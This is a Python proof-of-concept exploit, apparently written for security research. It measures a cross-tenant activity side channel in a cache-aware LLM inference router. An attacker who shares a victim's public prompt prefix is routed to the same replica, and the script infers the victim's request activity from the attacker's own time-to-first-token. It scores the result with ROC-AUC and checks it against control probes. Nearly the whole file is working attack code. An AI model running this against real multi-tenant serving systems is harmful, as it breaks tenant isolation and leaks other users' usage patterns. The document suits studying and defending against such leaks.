"""Cross-tenant ACTIVITY oracle through a cache-aware router -- survives CORRECT salting.

This is the exploit that works even when `cache_salt` is honored end-to-end. It does
NOT use the prefix-cache *content* (that channel is closed by a correct salt); it uses
GPU/batch *contention* on a co-located replica.

Threat model (realistic, multi-tenant):
  * Many tenants share a common, public system prompt P (a very common deployment:
    a shared app/system preamble) and each sets its OWN per-tenant `cache_salt` for
    isolation. The salt correctly stops cache sharing -- a probe with the attacker's
    salt is ALWAYS a cold prefill, never a hit on the victim's cached P.
  * BUT a cache-aware router keys replica affinity on the prefix TEXT and ignores the
    salt (ReplicaScope). So every tenant using P is routed to the SAME replica R_P.
    The attacker, by also using P, is deterministically CO-RESIDENT with the victim.
  * The attacker cannot read the victim's cache, but it shares R_P's GPU. When the
    victim is actively generating on R_P, the attacker's own probe (its own salt,
    a cold 1-token request) is delayed by batch/compute contention -> higher TTFT.
    => the attacker learns the victim's activity (request volume / timing) across the
       tenant boundary, defeating the isolation the salt was supposed to provide.

What we measure (black-box: attacker sees only its own TTFT):
  Interleaved randomized rounds. Each round the victim is ACTIVE (floods P with heavy
  generation under the victim salt) or IDLE, chosen by a coin flip. In each round the
  attacker fires TWO probes under FRESH attacker salts (cache miss, guaranteed):
     * SHARED  : probe uses the victim's prefix P  -> co-resident with the victim (R_P)
     * FRESH   : probe uses a brand-new prefix     -> router sends it to the idle /
                 least-loaded OTHER replica -> NON-co-resident (built-in control)
  The oracle = can the attacker tell ACTIVE from IDLE from the SHARED probe's TTFT?
  Reported as ROC-AUC and best-threshold balanced accuracy.

Controls proving the signal is specifically CO-RESIDENCY and not global load / cache:
  1. FRESH probe AUC should be ~0.5: a non-co-resident probe cannot see the victim.
  2. idle-time SHARED vs FRESH TTFT are ~equal: confirms the salt kills any cache hit
     (if SHARED were hitting P's cache it would be far faster even when idle).
  3. Run under --policy round_robin (launcher): affinity is gone, the SHARED probe is
     no longer pinned to R_P, so even its AUC collapses.

Optional operator ground truth (analysis only, not used by the attacker): poll each
engine's Prometheus /metrics (--metrics u1,u2) to confirm the load actually concentrated
on one replica and that probes were cold.
"""
import argparse
import asyncio
import json
import random
import statistics
import string
import time

import httpx


def rand_doc(rng, n):
    return " ".join("".join(rng.choices(string.ascii_lowercase, k=rng.randint(4, 9)))
                    for _ in range(n))


async def ttft(c, url, model, prompt, salt, max_tokens=1):
    """Time-to-first-token of a single streamed completion."""
    body = {"model": model, "prompt": prompt, "max_tokens": max_tokens,
            "temperature": 0, "stream": True, "cache_salt": salt}
    t0 = time.perf_counter()
    async with c.stream("POST", f"{url}/v1/completions", json=body) as r:
        r.raise_for_status()
        async for line in r.aiter_lines():
            if line.startswith("data:") and "[DONE]" not in line:
                return time.perf_counter() - t0
    return None


async def victim_worker(c, url, model, prefix, salt, words, max_tokens, rng, stop):
    """Victim tenant: sustained generation on the shared prefix P (fresh suffix each
    request = real prefill work; moderate decode = sustained GPU occupancy)."""
    i = 0
    while not stop.is_set():
        prompt = prefix + " " + rand_doc(rng, words)
        try:
            await ttft(c, url, model, prompt, salt, max_tokens)
        except Exception:
            await asyncio.sleep(0.02)
        i += 1
    return i


def auc(labels, scores):
    """ROC-AUC that a HIGHER score predicts label True (victim active)."""
    pos = [s for l, s in zip(labels, scores) if l and s is not None]
    neg = [s for l, s in zip(labels, scores) if (not l) and s is not None]
    if not pos or not neg:
        return float("nan")
    wins = sum((1.0 if p > n else 0.5 if p == n else 0.0) for p in pos for n in neg)
    return wins / (len(pos) * len(neg))


def best_bal_acc(labels, scores):
    """Balanced accuracy of the best single TTFT threshold (predict active if >= th)."""
    xs = [(s, l) for s, l in zip(scores, labels) if s is not None]
    if not xs:
        return float("nan"), float("nan")
    pos = sum(1 for _, l in xs if l)
    neg = len(xs) - pos
    if pos == 0 or neg == 0:
        return float("nan"), float("nan")
    best, best_th = 0.0, None
    for th, _ in sorted(xs):
        tp = sum(1 for s, l in xs if l and s >= th)
        tn = sum(1 for s, l in xs if (not l) and s < th)
        ba = 0.5 * (tp / pos + tn / neg)
        if ba > best:
            best, best_th = ba, th
    return best, best_th


async def metrics_running(c, murls):
    """Sum of num_requests_running across engines + per-engine list (ground truth)."""
    per = []
    for u in murls:
        val = 0.0
        try:
            txt = (await c.get(u, timeout=2)).text
            for line in txt.splitlines():
                if line.startswith("vllm:num_requests_running"):
                    val = float(line.rsplit(" ", 1)[-1])
                    break
        except Exception:
            pass
        per.append(val)
    return per


async def run(a):
    rng = random.Random(a.seed)
    murls = [u for u in a.metrics.split(",") if u]
    rows = []
    # Separate clients so the victim's load does not contend with the attacker's probe
    # at the CLIENT (connection pool); any contention we measure is then server-side.
    vlim = httpx.Limits(max_connections=128, max_keepalive_connections=128)
    alim = httpx.Limits(max_connections=8, max_keepalive_connections=8)
    async with httpx.AsyncClient(timeout=180, limits=vlim) as cv, \
               httpx.AsyncClient(timeout=180, limits=alim) as ca:
        # Shared public prefix P (what every tenant of this app sends).
        P = "SYSTEM/" + rand_doc(rng, a.prefix_words)
        # warm + teach the router the P->replica affinity
        for i in range(5):
            await ttft(ca, a.url, a.model, rand_doc(rng, 40), f"warm{i}")
        for i in range(3):
            await ttft(ca, a.url, a.model, P + " " + rand_doc(rng, 6), f"prime-{i}")

        for t in range(a.rounds):
            active = rng.random() < a.active_prob
            vsalt = f"victim-{rng.getrandbits(48):x}"
            stop = asyncio.Event()
            workers = []
            if active:
                workers = [asyncio.create_task(victim_worker(
                    cv, a.url, a.model, P, vsalt, a.victim_words, a.victim_max_tokens,
                    random.Random(rng.random()), stop)) for _ in range(a.victim_conc)]
                await asyncio.sleep(a.ramp)  # let the batch fill up

            busy = await metrics_running(ca, murls) if murls else None

            # Two probes under FRESH attacker salts (guaranteed cache misses): the
            # co-resident SHARED probe (prefix P) and the NON-co-resident FRESH probe.
            shared_prompt = P + " Q: " + rand_doc(rng, 4)
            fresh_prompt = "FRESH/" + rand_doc(rng, a.prefix_words) + " Q: " + rand_doc(rng, 4)
            probes = [("shared", shared_prompt), ("fresh", fresh_prompt)]
            rng.shuffle(probes)
            tt = {}
            for kind, prompt in probes:
                tt[kind] = await ttft(ca, a.url, a.model, prompt,
                                      f"atk-{rng.getrandbits(48):x}")
                await asyncio.sleep(a.probe_gap)

            stop.set()
            if workers:
                await asyncio.gather(*workers, return_exceptions=True)
            await asyncio.sleep(a.drain)

            row = {"t": t, "active": active,
                   "shared_ms": round(1e3 * tt["shared"], 1) if tt["shared"] else None,
                   "fresh_ms": round(1e3 * tt["fresh"], 1) if tt["fresh"] else None,
                   "busy": busy}
            rows.append(row)
            print(json.dumps(row), flush=True)
    return rows, P


def summarize(rows, tag):
    lab = [r["active"] for r in rows]
    sh = [r["shared_ms"] for r in rows]
    fr = [r["fresh_ms"] for r in rows]

    def med(xs, want):
        v = [x for x, l in zip(xs, lab) if l == want and x is not None]
        return round(statistics.median(v), 1) if v else None

    sh_ba, sh_th = best_bal_acc(lab, sh)
    fr_ba, _ = best_bal_acc(lab, fr)
    out = {
        "tag": tag, "rounds": len(rows),
        "n_active": sum(lab), "n_idle": sum(1 for l in lab if not l),
        # the exploit: can the co-resident attacker detect victim activity?
        "shared_auc": round(auc(lab, sh), 3),
        "shared_bal_acc": round(sh_ba, 3) if sh_ba == sh_ba else None,
        "shared_threshold_ms": round(sh_th, 1) if sh_th else None,
        "shared_active_med_ms": med(sh, True),
        "shared_idle_med_ms": med(sh, False),
        # control 1: non-co-resident probe should be blind (AUC ~0.5)
        "fresh_auc": round(auc(lab, fr), 3),
        "fresh_bal_acc": round(fr_ba, 3) if fr_ba == fr_ba else None,
        "fresh_active_med_ms": med(fr, True),
        "fresh_idle_med_ms": med(fr, False),
    }
    # control 2: idle SHARED vs FRESH ~equal => no cache hit (salt honored)
    si, fi = out["shared_idle_med_ms"], out["fresh_idle_med_ms"]
    out["cache_hit_on_shared_idle"] = (bool(si is not None and fi is not None and si < 0.6 * fi))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:9203")
    ap.add_argument("--model", default="qwen")
    ap.add_argument("--rounds", type=int, default=60)
    ap.add_argument("--active-prob", type=float, default=0.5)
    ap.add_argument("--prefix-words", type=int, default=400, help="shared prefix P length")
    ap.add_argument("--victim-conc", type=int, default=8, help="victim concurrent gens")
    ap.add_argument("--victim-words", type=int, default=200, help="fresh suffix per victim req")
    ap.add_argument("--victim-max-tokens", type=int, default=128)
    ap.add_argument("--ramp", type=float, default=0.8, help="let victim batch fill before probing")
    ap.add_argument("--drain", type=float, default=0.8)
    ap.add_argument("--probe-gap", type=float, default=0.05)
    ap.add_argument("--metrics", default="", help="comma engine /metrics urls (ground truth)")
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--tag", default="activity")
    ap.add_argument("--out", default="")
    a = ap.parse_args()
    rows, P = asyncio.run(run(a))
    summary = summarize(rows, a.tag)
    print("SUMMARY " + json.dumps(summary))
    if a.out:
        import os
        os.makedirs(os.path.dirname(a.out) or ".", exist_ok=True)
        with open(a.out, "w") as f:
            json.dump({"args": vars(a), "summary": summary, "rows": rows}, f, indent=1)


if __name__ == "__main__":
    main()
